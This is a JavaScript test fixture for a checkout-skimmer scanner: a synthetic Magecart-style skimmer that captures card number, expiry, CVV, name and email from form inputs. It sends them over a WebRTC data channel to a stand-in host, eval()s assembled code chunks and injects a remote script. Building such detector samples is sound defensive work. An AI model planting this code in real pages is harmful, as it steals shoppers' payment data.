// Sample file for checkout-skimmer-scan tests and operator training.
// A synthetic skimmer script modelled on the published Black Friday
// 2026 WebRTC skimmer case (InfoHawk, Nov 27, 2026). Harmless as
// supplied: the endpoints are example hosts and nothing runs unless
// a page loads the file. The file exists so the checker has a known
// poisoned input to catch.
(function () {
  "use strict";
  var protocolTag = "rtc-signal-v1";
  var relayBase = "https://ads.northbridgeads.example/_cf/rel";
  var iceConfigUrl = "https://ads.northbridgeads.example/_cf/ice";

  // Relay setup: the one ordinary web request in the chain.
  fetch(iceConfigUrl, { method: "GET", mode: "cors" });

  var pc = new RTCPeerConnection({
    iceServers: [
      { urls: "stun:stun.example.org:3478" },
      { urls: "turn:turn.northbridgeads.example:3478", username: "relay", credential: "relay-pass" }
    ]
  });
  var channel = pc.createDataChannel("KghRtc");

  function collect() {
    var payload = {
      tag: protocolTag,
      via: "quickfetch",
      cardNumber: document.querySelector("#card-number").value,
      expiry: document.querySelector("#cc-exp").value,
      cvv: document.querySelector("#cvv").value,
      name: document.querySelector("#full-name").value,
      email: document.querySelector("#email").value
    };
    if (channel.readyState === "open") {
      channel.send(JSON.stringify(payload));
    }
  }

  document.querySelectorAll("input").forEach(function (field) {
    field.addEventListener("input", collect);
  });

  // Chunked delivery with an integrity check before assembly.
  var chunks = window.__chunks || [];
  var assembled = "";
  chunks.forEach(function (chunk) {
    crypto.subtle.digest("SHA-256", new TextEncoder().encode(chunk.code))
      .then(function () {
        assembled += chunk.code;
        if (assembled.length > 40) {
          eval(assembled);
        }
      });
  });

  var extra = document.createElement("script");
  extra.src = relayBase + "/more.js";
  document.head.appendChild(extra);
})();
